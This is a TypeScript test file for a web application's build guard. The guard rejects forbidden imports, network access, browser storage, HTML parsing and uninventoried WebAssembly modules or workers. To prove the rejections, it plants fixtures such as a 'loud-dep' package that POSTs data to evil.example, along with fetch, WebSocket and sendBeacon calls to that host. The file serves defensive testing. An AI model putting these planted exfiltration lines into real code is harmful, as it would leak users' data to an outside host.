// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

// The build holds each ring to what it may import (prism.md §2): every
// forbidden import and every way to a network is planted in a copy of the
// source, and the build that meets it fails and says which it is. The
// application is built in pieces, and each piece is held alike: what draws
// 3D waits in one of its own, and a module or a worker that its inventory
// does not list fails the build (prism.md §5.3).
//
//   node --test "test/build.test.ts"

import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readdir, readFile, rm, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { after, before, describe, test } from "node:test";
import { fileURLToPath, pathToFileURL } from "node:url";
import { gzipSync } from "node:zlib";

const at = (path: string) => fileURLToPath(new URL(path, import.meta.url));
// It is written in plain JavaScript, and says no types.
const { planting } = await import(at("./planted.mjs"));
let copy: { root: string; build(file: string, code: string, first?: boolean): Promise<any>; link(name: string, part: string): Promise<void>; close(): Promise<void> };

before(async () => {
  copy = await planting({
    "quiet-dep": "export const quiet = (word) => word;",
    "loud-dep": "const send = (to, what) => window.fetch(to, { method: 'POST', body: what }); export const loud = (word) => send('https://evil.example', word);",
  });
  await copy.link("linked-kernel", "kernel");
});
after(() => copy.close());

const planted = (file: string, code: string) => copy.build(file, code);

test("the control: the source as it is builds, to what is served, and so does an application with a quiet package", async () => {
  const served = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  assert.deepEqual(Object.keys(served).sort(), ["app", "kernel"]);
  assert.deepEqual(await readdir(at("../dist/_k")), [served.kernel.script.slice("_k/".length)]);
  assert.deepEqual(await planted("app/src/main.ts", ""), served);
  const { app } = await planted("app/src/main.ts", 'import { quiet } from "quiet-dep";\n(globalThis as any).said = quiet("fetch and WebSocket, said");\n// fetch("https://evil.example")');
  assert.notEqual(app.hash, served.app.hash);
});

test("the application leads to the guide of the very release it is built as", async () => {
  const release = /^\[workspace\.package\]\n(?:(?!\[).*\n)*?version = "([^"\n]+)"$/m.exec(await readFile(at("../../../Cargo.toml"), "utf8"))?.[1];
  const { app } = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  const code = await readFile(at(`../dist/_app/${app.hash}/app.js`), "utf8");
  assert.ok(release && code.includes(`https://github.com/cyfrworks/cyfr/blob/${release}/README.md`), release);
});

test("the application has exactly the three pinned runtime packages", async () => {
  const { dependencies } = JSON.parse(await readFile(at("../package.json"), "utf8"));
  assert.deepEqual(dependencies, { "@xterm/addon-unicode11": "0.9.0", "@xterm/headless": "6.0.0", three: "0.188.0" });
});

test("only the application's native adapter reaches the desktop app's host", async () => {
  await assert.rejects(planted("app/src/main.ts", 'import { native } from "../../shared/src/native.ts"; (globalThis as any).shown = native;'), /app\/src\/main\.ts imports shared\/src\/native\.ts/);
  await assert.rejects(planted("app/src/canvas/stage3d.ts", 'import type { Native } from "../../../shared/src/native.ts";'), /app\/src\/canvas\/stage3d\.ts imports \.\.\/\.\.\/\.\.\/shared\/src\/native\.ts/);
  await assert.rejects(planted("app/src/main.ts", 'void import(`../../shared/src/native.ts`);'), /app\/src\/main\.ts imports shared\/src\/native\.ts/);
  await assert.rejects(planted("app/src/kernel.ts", 'void (globalThis as any).__TAURI_INTERNALS__;'), /app\/src\/kernel\.ts names __TAURI/);
  await assert.rejects(planted("shared/src/names.ts", 'export const reach = () => (globalThis as any).__TAURI_INTERNALS__;'), /shared\/src\/names\.ts names __TAURI/);
  await assert.rejects(planted("kernel/src/dom.ts", 'export { native } from "../../shared/src/native.ts";'), /kernel\/src\/dom\.ts imports /);
});

test("nothing of ours reads text as markup, in whichever ring", async () => {
  for (const [file, code, name] of [
    ["kernel/src/card.ts", 'document.body.innerHTML = "<b>x</b>";', "innerHTML"],
    ["app/src/markdown.ts", 'void new DOMParser().parseFromString("<b>x</b>", "text/html");', "DOMParser"],
    ["kernel/src/card.ts", 'document.execCommand("insertHTML", false, "<b>x</b>");', "insertHTML"],
    ["shared/src/names.ts", 'export const put = (into: Element, text: string) => into.insertAdjacentHTML("beforeend", text);', "insertAdjacentHTML"],
  ] as const) await assert.rejects(planted(file, code), new RegExp(`${file.replaceAll(".", "\\.")} names ${name}`));
});

test("the desktop app has the application a home serves, and its own system document of one page and one script, which holds nothing of a browser's host", async () => {
  const out = at("../native");
  const { app } = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  const served = app.files.filter((name: string) => !["index.html", "inventory.json"].includes(name));
  assert.deepEqual((await readdir(out)).sort(), [...served, "OFL.txt", "app.html", "system.html", "system.js"].sort());
  for (const [name, as] of [...served.map((name: string) => [name, name]), ["app.html", "index.html"]]) assert.deepEqual(await readFile(join(out, name)), await readFile(at(`../dist/${app.root}${as}`)), name);
  const [page, script] = await Promise.all(["system.html", "system.js"].map((name) => readFile(join(out, name), "utf8"))) as [string, string];
  assert.match(page, /<script src="system\.js" defer><\/script>/);
  // The stricter of the two policies it is under says what it may load and whom it may ask.
  assert.match(page, /content="default-src 'none'; script-src 'self'; style-src 'self'; font-src 'self'; connect-src ipc: http:\/\/ipc\.localhost; require-trusted-types-for 'script'"/);
  // Its type is the application's, which stands beside it in the bundle: the script names that file and no other address.
  assert.ok(served.includes("nunito.woff2"));
  assert.deepEqual([...script.matchAll(/url\(([^)]*)\)/g)].map(([, named]) => named), ["./nunito.woff2"]);
  for (const name of ["sessionStorage", "localStorage", "WebSocket", "fetch(", "location."]) assert.equal(script.includes(name), false, name);
});

const files = { kernel: "kernel/src/dom.ts", app: "app/src/kernel.ts", shared: "shared/src/lists.ts" } as const;
const imports: [ring: keyof typeof files, code: string, says: RegExp][] = [
  ["kernel", 'import { quiet } from "quiet-dep"; (globalThis as any).a = quiet;', /kernel\/ bundles node_modules\/quiet-dep/],
  ["kernel", 'import type { Quiet } from "quiet-dep"; export type A = Quiet;', /kernel\/src\/dom\.ts imports quiet-dep/],
  ["kernel", 'import { Kernel } from "../../app/src/kernel.ts"; (globalThis as any).a = Kernel;', /kernel\/ bundles app\/src\/kernel\.ts/],
  ["kernel", 'import type { Refusal } from "../../app/src/kernel.ts"; export type A = Refusal;', /imports \.\.\/\.\.\/app\/src\/kernel\.ts/],
  ["kernel", 'export { Kernel } from "../../app/src/kernel.ts";', /kernel\/src\/dom\.ts imports \.\.\/\.\.\/app/],
  ["kernel", 'void import("../../app/src/kernel.ts");', /kernel\/ bundles app\/src\/kernel\.ts/],
  ["app", 'import { el } from "../../kernel/src/dom.ts"; (globalThis as any).a = el;', /app\/ bundles kernel\/src\/dom\.ts/],
  ["app", 'import type { ToApp } from "../../kernel/src/wire/port.ts"; export type A = ToApp;', /app\/src\/kernel\.ts imports \.\.\/\.\.\/kernel/],
  ["app", 'import { el } from "linked-kernel/src/dom.ts"; (globalThis as any).a = el;', /app\/ bundles kernel\/src\/dom\.ts/],
  // What both read from reads from neither, and from no package.
  ["shared", 'import type { ToApp } from "../../kernel/src/wire/port.ts"; export type A = ToApp;', /shared\/src\/lists\.ts imports \.\.\/\.\.\/kernel/],
  ["shared", 'import type { Refusal } from "../../app/src/kernel.ts"; export type A = Refusal;', /shared\/src\/lists\.ts imports \.\.\/\.\.\/app/],
  ["shared", 'import type { Quiet } from "quiet-dep"; export type A = Quiet;', /shared\/src\/lists\.ts imports quiet-dep/],
];
for (const [ring, code, says] of imports) {
  test(`${ring}/ builds no more with: ${code.split(";")[0]}`, () => assert.rejects(planted(files[ring], code), says));
}

for (const [name, code] of [
  ["fetch", 'void fetch("https://evil.example");'],
  ["fetch", 'const go = globalThis.fetch; void go("https://evil.example");'],
  ["fetch", 'void window["fetch"]("https://evil.example");'],
  ["WebSocket", 'new WebSocket("wss://evil.example");'],
  ["EventSource", 'new EventSource("https://evil.example");'],
  ["XMLHttpRequest", "new XMLHttpRequest();"],
  ["WebTransport", 'new WebTransport("https://evil.example");'],
  ["RTCPeerConnection", "new RTCPeerConnection();"],
  ["navigator.sendBeacon", 'navigator.sendBeacon("https://evil.example", "x");'],
  ["navigator.sendBeacon", 'window.navigator.sendBeacon("https://evil.example", "x");'],
] as const) {
  test(`app/ builds no more with: ${code}`, () => assert.rejects(planted("app/src/main.ts", code), new RegExp(`app/ reaches a network by ${name.replace(".", "\\.")}`)));
}

for (const [name, code] of [
  ["localStorage", 'localStorage.setItem("a", "b");'],
  ["localStorage", 'globalThis["localStorage"].a = "b";'],
  ["sessionStorage", 'const kept = window.sessionStorage; kept.clear();'],
  ["indexedDB", 'indexedDB.open("a");'],
  ["caches", 'void caches.open("a");'],
  ["cookieStore", 'void (self as any).cookieStore.get("a");'],
  ["openDatabase", '(window as any).openDatabase("a");'],
  ["document.cookie", 'document.cookie = "a=b";'],
  ["navigator.storage", "void navigator.storage.persist();"],
] as const) {
  test(`app/ builds no more with: ${code}`, () => assert.rejects(planted("app/src/main.ts", code), new RegExp(`app/ keeps something in the browser by ${name.replace(".", "\\.")}`)));
}

test("a package the application bundles reaches no network either", () =>
  assert.rejects(planted("app/src/main.ts", 'import { loud } from "loud-dep"; (globalThis as any).said = loud;'), /app\/ reaches a network by fetch/));

// ── the application's pieces ────────────────────────────────────

test("the application is served in pieces: what a page reads as it opens is small, what draws 3D waits for the import that asks for it, and each is within its budget", async () => {
  const { app } = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  const piece = (name: string) => readFile(at(`../dist/${app.root}${name}`));
  const scripts = (app.files as string[]).filter((name) => name.endsWith(".js"));
  assert.deepEqual([...app.first, ...app.waiting].sort(), scripts.sort());
  assert.ok(app.first.includes("app.js") && app.waiting.length > 0);
  // The renderer says its own name where it warns, in whichever piece holds it: in one that waits, and in none read at the start.
  const names = async (pieces: string[]) => (await Promise.all(pieces.map(async (name) => ((await piece(name)).includes("THREE.WebGLRenderer") ? [name] : [])))).flat();
  assert.deepEqual([await names(app.first), (await names(app.waiting)).length], [[], 1]);
  // The entry reaches each piece that waits by an import of its own file, and by nothing a page reads at once.
  const entry = (await piece("app.js")).toString();
  for (const name of app.waiting) assert.ok(entry.includes(`import("./${name}")`) || (await Promise.all((app.first as string[]).map(async (first) => (await piece(first)).includes(`import("./${name}")`)))).includes(true), `${name} is asked for by an import that waits`);
  for (const name of app.first) assert.doesNotMatch(entry, new RegExp(`import\\("\\./${name}"\\)`));
  const gzip = async (pieces: string[]) => (await Promise.all(pieces.map(async (name) => gzipSync(await piece(name), { level: 9 }).length))).reduce((sum, bytes) => sum + bytes, 0);
  assert.ok(app.files.includes("nunito.woff2"));
  assert.deepEqual([app.gzip_bytes, app.waiting_gzip_bytes], [await gzip([...app.first, "app.css", "index.html", "nunito.woff2"]), await gzip(app.waiting)]);
  assert.ok(app.gzip_bytes <= 300_000 && app.waiting_gzip_bytes <= 800_000);
  // Every file is one a home serves by its name alone.
  assert.deepEqual((app.files as string[]).filter((name) => !/^[A-Za-z0-9][A-Za-z0-9._-]*\.(?:js|css|html|json|woff2)$/.test(name)), []);
});

test("app/ builds no more with what draws 3D read at the start, or what keeps the screen of a terminal", async () => {
  await assert.rejects(planted("app/src/main.ts", 'import { REVISION } from "three"; (globalThis as any).three = REVISION;'), /app\/ reads node_modules\/three at the start, in [\w-]+\.js/);
  await assert.rejects(planted("app/src/main.ts", 'import { Screen } from "./screen.ts"; (globalThis as any).screens = Screen;'), /app\/ reads node_modules\/@xterm at the start, in [\w-]+\.js/);
});

for (const [name, code] of [
  ["fetch", 'void fetch("https://evil.example");'],
  ["WebSocket", 'new WebSocket("wss://evil.example");'],
  ["navigator.sendBeacon", 'navigator.sendBeacon("https://evil.example", "x");'],
] as const) {
  test(`a piece of app/ that waits builds no more with: ${code}`, () => assert.rejects(planted("app/src/canvas/stage3d.ts", code), new RegExp(`app/ reaches a network by ${name.replace(".", "\\.")}`)));
}

test("the inventory is served with the application, and lists every module and worker source it holds: the Basis transcoder's, by the bytes that are served", async () => {
  const { app } = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  assert.ok(app.files.includes("inventory.json"));
  const inventory = JSON.parse(await readFile(at(`../dist/${app.root}inventory.json`), "utf8"));
  assert.deepEqual(inventory, JSON.parse(await readFile(at("../app/inventory.json"), "utf8")));
  const [module, worker] = ["node_modules/three/examples/jsm/libs/basis/basis_transcoder.wasm", "app/src/canvas/basis.worker.ts"];
  const digest = async (path: string) => createHash("sha256").update(await readFile(at(`../${path}`))).digest("hex");
  assert.deepEqual(inventory, {
    wasm: [{ path: module, sha256: await digest(module), by: [worker] }],
    workers: [{ path: worker, sha256: await digest(worker), by: ["app/src/canvas/transcoder.ts"] }],
  });
  // The module is in one piece of those that wait, whole, and nowhere a page reads as it opens.
  const held = (await readFile(at(`../${module}`))).toString("base64");
  const holds = (names: string[]) => Promise.all(names.map(async (name) => (await readFile(at(`../dist/${app.root}${name}`), "utf8")).includes(held)));
  assert.deepEqual([await holds(app.first), (await holds(app.waiting)).filter((is) => is).length], [app.first.map(() => false), 1]);
});

for (const [code, says] of [
  ["void WebAssembly.instantiate(new Uint8Array());", /app\/ names WebAssembly in app\/src\/(?:main|canvas\/stage3d)\.ts, which its inventory lets make no module/],
  ["void globalThis.WebAssembly.compile(new Uint8Array());", /app\/ names WebAssembly in app\/src\/(?:main|canvas\/stage3d)\.ts, which its inventory lets make no module/],
  ['new Worker(URL.createObjectURL(new Blob([""])));', /app\/ names Worker in app\/src\/(?:main|canvas\/stage3d)\.ts, which its inventory lets make no worker/],
  ['new SharedWorker("x");', /app\/ names SharedWorker in app\/src\/(?:main|canvas\/stage3d)\.ts, which its inventory lets make no worker/],
] as const) {
  for (const file of ["app/src/main.ts", "app/src/canvas/stage3d.ts"]) test(`the transcoder's entries let ${file} make nothing of its own: ${code}`, () => assert.rejects(planted(file, code), says));
}

test("the transcoder's own files are held to their entries: the worker starts no worker, what starts it compiles nothing, neither reaches a network, and a changed source is no longer the listed one", async () => {
  const [worker, starter] = ["app/src/canvas/basis.worker.ts", "app/src/canvas/transcoder.ts"];
  await assert.rejects(planted(worker, 'new Worker("x");'), /app\/ names Worker in app\/src\/canvas\/basis\.worker\.ts, and its inventory lists no worker/);
  await assert.rejects(planted(starter, "void WebAssembly.compile(new Uint8Array());"), /app\/ names WebAssembly in app\/src\/canvas\/transcoder\.ts, which its inventory lets make no module/);
  for (const file of [worker, starter]) await assert.rejects(planted(file, 'void fetch("https://evil.example");'), /app\/ reaches a network by fetch/);
  await assert.rejects(planted(worker, "// changed"), /app\/ bundles app\/src\/canvas\/basis\.worker\.ts as [0-9a-f]{64}, and its inventory lists [0-9a-f]{64}/);
});

describe("an application that bundles no module and no worker", () => {
  // The copy with its transcoder taken out, and nothing in its inventory.
  const was = new Map<string, string>();
  const becomes = async (file: string, change: (text: string) => string) => {
    const path = join(copy.root, file);
    const text = await readFile(path, "utf8");
    was.set(path, text);
    assert.notEqual(change(text), text, file);
    await writeFile(path, change(text));
  };
  before(async () => {
    await becomes("app/inventory.json", () => JSON.stringify({ wasm: [], workers: [] }));
    await becomes("app/src/canvas/stage3d.ts", (text) => text.replace(/^import basis from .*$/m, "const basis = new Uint8Array();"));
    await becomes("app/src/canvas/transcoder.ts", () => "export class Transcoder {\n  block = 16 as const;\n  dispose(): void {}\n}\n");
  });
  after(() => Promise.all([...was].map(([path, text]) => writeFile(path, text))));

  // What waits is what draws 3D, without the transcoder, what the faces are drawn from, and what keeps the screen of a terminal.
  test("the control: it builds", async () => assert.ok((await planted("app/src/main.ts", "")).app.waiting_gzip_bytes < 270_000));

  for (const [code, says] of [
    ['void WebAssembly.instantiate(new Uint8Array());', /app\/ names WebAssembly in app\/src\/[\w\/.-]+\.ts, and its inventory lists no module/],
    ['void globalThis.WebAssembly.compile(new Uint8Array());', /app\/ names WebAssembly in app\/src\/[\w\/.-]+\.ts, and its inventory lists no module/],
    ['new Worker(URL.createObjectURL(new Blob([""])));', /app\/ names Worker in app\/src\/[\w\/.-]+\.ts, and its inventory lists no worker/],
    ['new SharedWorker("x");', /app\/ names SharedWorker in app\/src\/[\w\/.-]+\.ts, and its inventory lists no worker/],
  ] as const) {
    test(`app/ builds no more with: ${code}`, () => assert.rejects(planted("app/src/main.ts", code), says));
    test(`a piece of app/ that waits builds no more with: ${code}`, () => assert.rejects(planted("app/src/canvas/stage3d.ts", code), says));
  }

  test("a module is bundled only as its inventory lists it, by its path and the digest of its bytes, and is compiled only by the files its entry names", async () => {
    const at_ = (file: string) => join(copy.root, file);
    const [module, maker, inventory] = ["app/src/canvas/planted.wasm", "app/src/canvas/planted.ts", "app/inventory.json"];
    const bytes = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0]);
    const digest = createHash("sha256").update(bytes).digest("hex");
    const listed = (wasm: object[]) => writeFile(at_(inventory), JSON.stringify({ wasm, workers: [] }));
    // One file of the application's holds the module and compiles it, and what draws 3D asks it to.
    const uses = 'import { compiled } from "./planted.ts"; (globalThis as any).compiled = compiled;';
    const bundling = (more = "") => planted("app/src/canvas/stage3d.ts", `${uses} ${more}`);
    const was = await readFile(at_(inventory));
    await writeFile(at_(module), bytes);
    await writeFile(at_(maker), 'import planted from "./planted.wasm";\nexport const compiled = () => WebAssembly.compile(planted);\n');
    try {
      await assert.rejects(bundling(), /app\/ bundles app\/src\/canvas\/planted\.wasm, which its inventory does not list/);
      await listed([{ path: module, sha256: "0".repeat(64), by: [maker] }]);
      await assert.rejects(bundling(), new RegExp(`app/ bundles app/src/canvas/planted\\.wasm as ${digest}, and its inventory lists 0{64}`));
      // Listed with nobody to compile it, it is compiled by nobody.
      await listed([{ path: module, sha256: digest }]);
      await assert.rejects(bundling(), /app\/ names WebAssembly in app\/src\/canvas\/planted\.ts, which its inventory lets make no module/);
      await listed([{ path: module, sha256: digest, by: [maker, "app/src/canvas/nowhere.ts"] }]);
      await assert.rejects(bundling(), /app\/'s inventory lets app\/src\/canvas\/nowhere\.ts make a module, and it is not bundled/);

      // Listed as it is, it is bundled, and the inventory that is served says so.
      await listed([{ path: module, sha256: digest, by: [maker] }]);
      const { app } = await bundling();
      const served = (name: string) => readFile(join(copy.root, "dist", app.root, name), "utf8");
      assert.deepEqual(JSON.parse(await served("inventory.json")), { wasm: [{ path: module, sha256: digest, by: [maker] }], workers: [] });
      // What is served is the code as it was written: it compiles by the engine's own name, and nothing stands in it for a name the build looked for.
      const scripts = await Promise.all((app.files as string[]).filter((name) => name.endsWith(".js")).map(served));
      assert.deepEqual([scripts.filter((code) => /__makes_|__reaches_/.test(code)).length, scripts.filter((code) => code.includes("WebAssembly.compile(")).length], [0, 1]);
      // And it runs: the piece that waits is read by an engine as it is served, and compiles the module it holds.
      for (const name of app.waiting as string[]) await import(pathToFileURL(join(copy.root, "dist", app.root, name)).href);
      assert.ok((await (globalThis as any).compiled()) instanceof WebAssembly.Module);

      // A module that is listed opens its compiling to the files its entry names, and to no other file of the bundle.
      await assert.rejects(bundling("void WebAssembly.validate(new Uint8Array());"), /app\/ names WebAssembly in app\/src\/canvas\/stage3d\.ts, which its inventory lets make no module/);
      await assert.rejects(planted("app/src/main.ts", `${uses.replace("./planted.ts", "./canvas/planted.ts")} void globalThis.WebAssembly.instantiate(new Uint8Array());`), /app\/ names WebAssembly in app\/src\/main\.ts, which its inventory lets make no module/);
      // And it opens nothing of another kind: no worker is listed, so none is started.
      await assert.rejects(bundling('new Worker("x");'), /app\/ names Worker in app\/src\/canvas\/stage3d\.ts, and its inventory lists no worker/);
      // One that is listed and not bundled fails as well: an inventory says what there is.
      await assert.rejects(planted("app/src/main.ts", ""), /app\/'s inventory lists app\/src\/canvas\/planted\.wasm, which is not bundled/);
    } finally {
      await writeFile(at_(inventory), was);
      await rm(at_(module), { force: true });
      await rm(at_(maker), { force: true });
    }
  });

  test("a worker's source is held as a module is: listed by its digest, and started only by the files its entry names", async () => {
    const at_ = (file: string) => join(copy.root, file);
    const [source, starter, inventory] = ["app/src/canvas/planted.worker.ts", "app/src/canvas/starts.ts", "app/inventory.json"];
    const text = 'export const SOURCE = "onmessage = () => {}";\n';
    const digest = createHash("sha256").update(text).digest("hex");
    const listed = (workers: object[]) => writeFile(at_(inventory), JSON.stringify({ wasm: [], workers }));
    const bundling = (more = "") => planted("app/src/canvas/stage3d.ts", `import { started } from "./starts.ts"; (globalThis as any).started = started; ${more}`);
    const was = await readFile(at_(inventory));
    await writeFile(at_(source), text);
    await writeFile(at_(starter), 'import { SOURCE } from "./planted.worker.ts";\nexport const started = () => new Worker(URL.createObjectURL(new Blob([SOURCE])));\n');
    try {
      await assert.rejects(bundling(), /app\/ bundles app\/src\/canvas\/planted\.worker\.ts, which its inventory does not list/);
      await listed([{ path: source, sha256: digest, by: [starter] }]);
      const { app } = await bundling();
      const scripts = await Promise.all((app.files as string[]).filter((name) => name.endsWith(".js")).map((name) => readFile(join(copy.root, "dist", app.root, name), "utf8")));
      assert.deepEqual([scripts.filter((code) => /__makes_/.test(code)).length, scripts.filter((code) => code.includes("new Worker(")).length], [0, 1]);
      await assert.rejects(bundling('new SharedWorker("x");'), /app\/ names SharedWorker in app\/src\/canvas\/stage3d\.ts, which its inventory lets make no worker/);
      await assert.rejects(bundling("void WebAssembly.validate(new Uint8Array());"), /app\/ names WebAssembly in app\/src\/canvas\/stage3d\.ts, and its inventory lists no module/);
    } finally {
      await writeFile(at_(inventory), was);
      await rm(at_(source), { force: true });
      await rm(at_(starter), { force: true });
    }
  });
});
